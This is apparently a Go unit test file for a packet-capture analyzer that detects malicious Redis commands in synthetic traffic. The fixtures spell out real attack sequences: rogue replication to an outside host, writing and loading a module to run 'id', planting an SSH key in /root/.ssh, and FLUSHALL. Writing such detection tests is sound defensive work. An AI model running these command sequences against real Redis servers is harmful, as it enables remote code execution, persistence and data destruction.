package pcap

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

func buildRESP2(args ...string) []byte {
	var b strings.Builder
	fmt.Fprintf(&b, "*%d\r\n", len(args))
	for _, a := range args {
		fmt.Fprintf(&b, "$%d\r\n%s\r\n", len(a), a)
	}
	return []byte(b.String())
}

func TestWave6_RedisRESP2RogueReplicationAndModuleRCE(t *testing.T) {
	at := t0
	var frames []frame
	seqC, seqS := uint32(1000), uint32(5000)
	add := func(toServer bool, flags byte, p []byte) {
		if toServer {
			frames = append(frames, frame{at, ether(ipv4Packet("10.20.0.5", "10.20.0.80", ProtoTCP, tcpSeg(54321, 6379, seqC, seqS, flags, p)))})
			seqC += uint32(len(p))
			if flags&FlagSYN != 0 {
				seqC++
			}
		} else {
			frames = append(frames, frame{at, ether(ipv4Packet("10.20.0.80", "10.20.0.5", ProtoTCP, tcpSeg(6379, 54321, seqS, seqC, flags, p)))})
			seqS += uint32(len(p))
			if flags&FlagSYN != 0 {
				seqS++
			}
		}
		at = at.Add(10 * time.Millisecond)
	}

	add(true, FlagSYN, nil)
	add(false, FlagSYN|FlagACK, nil)
	add(true, FlagACK, nil)

	// Routine PING/GET should be parsed silently without emitting RedisRecord noise.
	add(true, 0x18, buildRESP2("PING"))
	add(false, 0x18, []byte("+PONG\r\n"))
	add(true, 0x18, buildRESP2("GET", "session:12345"))
	add(false, 0x18, []byte("$-1\r\n"))

	// AUTH with secret must redact the password.
	add(true, 0x18, buildRESP2("AUTH", "SuperSecretRedisPass123"))
	add(false, 0x18, []byte("+OK\r\n"))

	// Rogue replication + CONFIG SET dir/dbfilename + MODULE LOAD + SYSTEM.EXEC + SLAVEOF NO ONE
	// Split a RESP2 command across two TCP segments to verify streaming reassembly.
	slaveCmd := buildRESP2("SLAVEOF", "198.51.100.77", "21000")
	add(true, 0x18, slaveCmd[:15])
	add(true, 0x18, slaveCmd[15:])
	add(false, 0x18, []byte("+OK\r\n"))

	add(true, 0x18, buildRESP2("CONFIG", "SET", "dir", "/tmp"))
	add(true, 0x18, buildRESP2("CONFIG", "SET", "dbfilename", "module.so"))
	add(true, 0x18, buildRESP2("MODULE", "LOAD", "/tmp/module.so"))
	add(true, 0x18, buildRESP2("SYSTEM.EXEC", "id"))
	add(true, 0x18, buildRESP2("SLAVEOF", "NO", "ONE"))

	an := analyze(t, frames)

	if len(an.Conversations) == 0 || an.Conversations[0].Application != "redis" {
		t.Fatalf("expected conversation Application=redis, got %+v", an.Conversations)
	}
	if len(an.Redis) != 7 {
		t.Fatalf("got %d Redis records, want 7: %+v", len(an.Redis), an.Redis)
	}

	// Verify AUTH password redaction.
	if an.Redis[0].Command != "AUTH" || strings.Contains(an.Redis[0].Args, "SuperSecretRedisPass123") || !strings.Contains(an.Redis[0].Args, "[REDACTED]") {
		t.Errorf("expected redacted AUTH record, got %+v", an.Redis[0])
	}
	// Verify SLAVEOF rogue_replication indicator.
	if an.Redis[1].Command != "SLAVEOF" || !sliceHas(an.Redis[1].Indicators, "rogue_replication") {
		t.Errorf("expected SLAVEOF rogue_replication, got %+v", an.Redis[1])
	}
	// Verify CONFIG SET dir / dbfilename.
	if an.Redis[2].Command != "CONFIG" || !sliceHas(an.Redis[2].Indicators, "config_write_path") {
		t.Errorf("expected CONFIG SET dir config_write_path, got %+v", an.Redis[2])
	}
	if an.Redis[3].Command != "CONFIG" || !sliceHas(an.Redis[3].Indicators, "config_write_path") {
		t.Errorf("expected CONFIG SET dbfilename config_write_path, got %+v", an.Redis[3])
	}
	// Verify MODULE LOAD & SYSTEM.EXEC.
	if an.Redis[4].Command != "MODULE" || !sliceHas(an.Redis[4].Indicators, "module_load") {
		t.Errorf("expected MODULE LOAD module_load, got %+v", an.Redis[4])
	}
	if an.Redis[5].Command != "SYSTEM.EXEC" || !sliceHas(an.Redis[5].Indicators, "module_exec") {
		t.Errorf("expected SYSTEM.EXEC module_exec, got %+v", an.Redis[5])
	}
	// Verify SLAVEOF NO ONE is labeled replication_reset (not rogue_replication).
	if an.Redis[6].Command != "SLAVEOF" || !sliceHas(an.Redis[6].Indicators, "replication_reset") || sliceHas(an.Redis[6].Indicators, "rogue_replication") {
		t.Errorf("expected SLAVEOF NO ONE replication_reset, got %+v", an.Redis[6])
	}
}

func TestWave6_RedisInlineCommandsAndLargeBulkSkip(t *testing.T) {
	at := t0
	var frames []frame
	seqC, seqS := uint32(2000), uint32(9000)
	add := func(toServer bool, flags byte, p []byte) {
		if toServer {
			frames = append(frames, frame{at, ether(ipv4Packet("10.20.0.9", "10.20.0.81", ProtoTCP, tcpSeg(55100, 6379, seqC, seqS, flags, p)))})
			seqC += uint32(len(p))
			if flags&FlagSYN != 0 {
				seqC++
			}
		} else {
			frames = append(frames, frame{at, ether(ipv4Packet("10.20.0.81", "10.20.0.9", ProtoTCP, tcpSeg(6379, 55100, seqS, seqC, flags, p)))})
			seqS += uint32(len(p))
			if flags&FlagSYN != 0 {
				seqS++
			}
		}
		at = at.Add(10 * time.Millisecond)
	}

	add(true, FlagSYN, nil)
	add(false, FlagSYN|FlagACK, nil)
	add(true, FlagACK, nil)

	// Inline Redis SSH key persistence sequence.
	add(true, 0x18, []byte("CONFIG SET dir /root/.ssh\r\n"))
	add(true, 0x18, []byte("CONFIG SET dbfilename authorized_keys\r\n"))
	add(true, 0x18, []byte("SET pubkey \"\\n\\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyDataForForensicUnitTest ops@host\\n\\n\"\r\n"))
	add(true, 0x18, []byte("SAVE\r\n"))

	// Oversized bulk string in RESP2 SET followed by FLUSHALL to verify bulk-skipping keeps stream synced.
	bigVal := strings.Repeat("A", 8192)
	add(true, 0x18, buildRESP2("SET", "blob", bigVal))
	add(true, 0x18, buildRESP2("FLUSHALL"))

	an := analyze(t, frames)
	if len(an.Redis) != 5 {
		t.Fatalf("got %d Redis records, want 5: %+v", len(an.Redis), an.Redis)
	}
	if !sliceHas(an.Redis[2].Indicators, "ssh_key_write") {
		t.Errorf("expected ssh_key_write on SET pubkey, got %+v", an.Redis[2])
	}
	if an.Redis[3].Command != "SAVE" || !sliceHas(an.Redis[3].Indicators, "persistence_save") {
		t.Errorf("expected SAVE persistence_save, got %+v", an.Redis[3])
	}
	if an.Redis[4].Command != "FLUSHALL" || !sliceHas(an.Redis[4].Indicators, "destructive_flush") {
		t.Errorf("expected FLUSHALL after large bulk SET, got %+v", an.Redis[4])
	}
}

func sliceHas(ss []string, want string) bool {
	for _, s := range ss {
		if s == want {
			return true
		}
	}
	return false
}
